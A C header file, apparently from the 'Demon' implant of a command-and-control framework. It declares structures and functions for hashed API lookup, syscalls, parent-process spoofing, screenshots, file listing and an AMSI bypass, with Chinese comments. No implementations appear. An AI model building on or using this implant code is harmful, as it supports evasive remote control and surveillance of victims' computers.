#ifndef DEMON_WIN32_H
#define DEMON_WIN32_H

#include <tlhelp32.h>
#include <winsock2.h>
#include <mscoree.h>
#include <shellapi.h>
#include <winhttp.h>

#include <common/Macros.h>
#include <common/Native.h>

#include <core/Syscalls.h>

#include <iphlpapi.h>
#include <lm.h>

#define HASH_KEY 5381
#define WIN_FUNC(x) __typeof__(x) * x;

#define DEREF( name )       *( UINT_PTR* ) ( name )
#define DEREF_32( name )    *( DWORD* )    ( name )
#define DEREF_16( name )    *( WORD* )     ( name )

#define MAX( a, b ) ( ( a ) > ( b ) ? ( a ) : ( b ) )
#define MIN( a, b ) ( ( a ) < ( b ) ? ( a ) : ( b ) )

typedef struct _DIR_OR_FILE
{
    WCHAR      FileName[MAX_PATH+1];
    SYSTEMTIME FileTime;
    SYSTEMTIME SystemTime;
    BOOL       IsDir;
    UINT64     Size;

    struct _DIR_OR_FILE* Next;
} DIR_OR_FILE, *PDIR_OR_FILE;

typedef struct _SUB_DIR
{
    WCHAR       Path[MAX_PATH+1];

    struct _SUB_DIR* Next;
} SUB_DIR, *PSUB_DIR;

typedef struct _ROOT_DIR
{
    WCHAR        Path[MAX_PATH+1];
    PDIR_OR_FILE Content;
    UINT32       NumFiles;
    UINT32       NumFolders;
    UINT64       TotalFileSize;

    struct _ROOT_DIR* Next;
} ROOT_DIR, *PROOT_DIR;

typedef struct
{
    PVOID TebInformation;
    ULONG TebOffset;
    ULONG BytesToRead;
} THREAD_TEB_INFORMATION;

typedef struct _BUFFER
{
    PVOID  Buffer;
    UINT32 Length;
} BUFFER, *PBUFFER;

typedef struct _ANONPIPE
{
    HANDLE StdOutRead;
    HANDLE StdOutWrite;
} ANONPIPE, *PANONPIPE;

typedef enum _PS_ATTRIBUTE_NUM
{
    PsAttributeParentProcess = 0  /*0x0*/,
    PsAttributeDebugObject   = 1  /*0x1*/,
    PsAttributeToken         = 2  /*0x2*/,
    PsAttributeClientId      = 3  /*0x3*/,
    PsAttributeTebAddress    = 4  /*0x4*/,
    PsAttributeImageName     = 5  /*0x5*/,
    PsAttributeImageInfo     = 6  /*0x6*/,
    PsAttributeMemoryReserve = 7  /*0x7*/,
    PsAttributePriorityClass = 8  /*0x8*/,
    PsAttributeErrorMode     = 9  /*0x9*/,
    PsAttributeStdHandleInfo = 10 /*0xA*/,
    PsAttributeHandleList    = 11 /*0xB*/,
    PsAttributeMax           = 12 /*0xC*/
}PS_ATTRIBUTE_NUM, *PPS_ATTRIBUTE_NUM;

typedef struct _PROC_THREAD_ATTRIBUTE_ENTRY
{
    ULONG_PTR  Attribute;
    ULONG_PTR  Size;
    ULONG_PTR* pValue;
    ULONG_PTR  Unknown;
} PROC_THREAD_ATTRIBUTE_ENTRY, *PPROC_THREAD_ATTRIBUTE_ENTRY;

typedef struct __attribute__((packed))
{
    ULONG ExtendedProcessInfo;
    ULONG ExtendedProcessInfoBuffer;
} EXTENDED_PROCESS_INFORMATION, *PEXTENDED_PROCESS_INFORMATION;

typedef struct _PROC_THREAD_ATTRIBUTE_LIST
{
    ULONG_PTR                   Length;
    PROC_THREAD_ATTRIBUTE_ENTRY Entry;
} PROC_THREAD_ATTRIBUTE_LIST, *PPROC_THREAD_ATTRIBUTE_LIST;

/* mingw-w64 在 _WIN32_WINNT < 0x0600 时不声明 Vista 引入的进程属性列表 API，
 * 也不定义 STARTUPINFOEXW / PROC_THREAD_ATTRIBUTE_PARENT_PROCESS。
 * 为兼容团队现有工具链，这里按 WinSDK 原型与取值自行补齐。
 * PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = ProcThreadAttributeValue(0, FALSE, TRUE, FALSE)。 */
/* 扩展启动信息：STARTUPINFOEXW 的最小兼容版本。
 * 不直接使用系统名，避免与高版本 SDK 的 typedef 冲突。 */
typedef struct _ARCHON_STARTUPINFOEXW
{
    STARTUPINFOW                StartupInfo;     /* 基础启动信息，cb 需填本结构大小 */
    PPROC_THREAD_ATTRIBUTE_LIST lpAttributeList; /* 属性列表，NULL 时无法使用扩展启动 */
} ARCHON_STARTUPINFOEXW, *PARCHON_STARTUPINFOEXW;

#if !defined( _WIN32_WINNT ) || ( _WIN32_WINNT < 0x0600 )
BOOL WINAPI InitializeProcThreadAttributeList(
    OUT PPROC_THREAD_ATTRIBUTE_LIST lpAttributeList,
    IN  DWORD                       dwAttributeCount,
    IN  DWORD                       dwFlags,
    OUT PSIZE_T                     lpSize
);

BOOL WINAPI UpdateProcThreadAttribute(
    IN OUT PPROC_THREAD_ATTRIBUTE_LIST lpAttributeList,
    IN     DWORD                        dwFlags,
    IN     DWORD_PTR                    Attribute,
    IN     PVOID                        lpValue,
    IN     SIZE_T                       cbSize,
    OUT    PVOID                        lpPreviousValue,
    IN OUT PSIZE_T                      lpReturnSize
);

VOID WINAPI DeleteProcThreadAttributeList(
    IN OUT PPROC_THREAD_ATTRIBUTE_LIST lpAttributeList
);
#endif

/* 进程属性列表里“伪造父进程”的属性编号（0x00020000）。 */
#define ARCHON_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS 0x00020000UL

/* EXTENDED_STARTUPINFO_PRESENT：告诉 CreateProcessW 使用 STARTUPINFOEXW。 */
#define ARCHON_EXTENDED_STARTUPINFO_PRESENT         0x00080000UL

typedef PSYSTEM_PROCESS_INFORMATION  PSYS_PROC_INFO;
typedef SECURITY_QUALITY_OF_SERVICE  SEC_QUALITY_SERVICE;
typedef OBJECT_ATTRIBUTES            OBJ_ATTR;
typedef OBJECT_ATTRIBUTES            OBJ_ATTR;
typedef PROC_THREAD_ATTRIBUTE_LIST   THD_ATTR_LIST;
typedef PROCESS_INFORMATION          PROC_INFO;

DWORD HashStringA(
    IN PCHAR String
);

ULONG HashEx(
    IN PVOID String,
    IN ULONG Length,
    IN BOOL  Upper
);

PVOID LdrFunctionAddr(
    IN PVOID Module,
    IN ULONG   Hash
);

UINT32 GetSyscallSize(
    VOID
);

PVOID LdrModulePeb(
    IN DWORD hash
);

PVOID LdrModulePebByString(
    IN LPWSTR Module
);

PVOID LdrModuleSearch(
    IN LPWSTR ModuleName
);

PVOID LdrModuleLoad(
    IN LPSTR ModuleName
);

BOOL ProcessCreate(
    IN  BOOL                 x86,
    IN  LPWSTR               App,
    IN  LPWSTR               CmdLine,
    IN  DWORD                Flags,
    OUT PROCESS_INFORMATION* ProcessInfo,
    IN  BOOL                 Piped,
    IN  PANONPIPE            AnonPipes
);

BOOL ProcessTerminate(
    IN HANDLE hProcess,
    IN DWORD  Pid
);

BOOL ProcessIsWow(
    IN HANDLE hProcess
);

HANDLE ProcessOpen(
    IN DWORD Pid,
    IN DWORD Access
);

NTSTATUS ProcessSnapShot(
    OUT PSYSTEM_PROCESS_INFORMATION* Buffer,
    OUT PSIZE_T Size
);

BOOL ReadLocalFile(
    IN  LPCWSTR FileName,
    OUT PVOID*  FileContent,
    OUT PDWORD  FileSize
);

BOOL WinScreenshot(
    OUT PVOID*  ImagePointer,
    OUT PSIZE_T ImageSize,
    OUT PCHAR*  ErrorReason,
    OUT PDWORD  ErrorCode
);

BOOL AnonPipesInit(
    OUT PANONPIPE AnonPipes
);

VOID AnonPipesRead(
    IN PANONPIPE AnonPipes,
    IN UINT32    RequestID
);

BOOL PipeWrite(
    IN HANDLE Handle,
    IN PBUFFER Buffer
);

BOOL PipeRead(
    IN  HANDLE Handle,
    OUT PBUFFER Buffer
);

BOOL CfgQueryEnforced(
    VOID
);

VOID CfgAddressAdd(
    IN PVOID ImageBase,
    IN PVOID Function
);

BOOL EventSet(
    IN HANDLE Event
);

BOOL BypassPatchAMSI(
    VOID
);

ULONG RandomNumber32(
    VOID
);

BOOL RandomBool(
    VOID
);

ULONG64 SharedTimestamp(
    VOID
);

VOID SharedSleep(
    ULONG64 Delay
);

VOID ShuffleArray(
    _Inout_ PVOID* array,
    IN     SIZE_T n
);

PROOT_DIR listDir(
    IN LPWSTR StartPath,
    IN BOOL   SubDirs,
    IN BOOL   FilesOnly,
    IN BOOL   DirsOnly,
    IN LPWSTR Starts,
    IN LPWSTR Contains,
    IN LPWSTR Ends,
    IN UINT32 MaxLevelDeep);

#endif
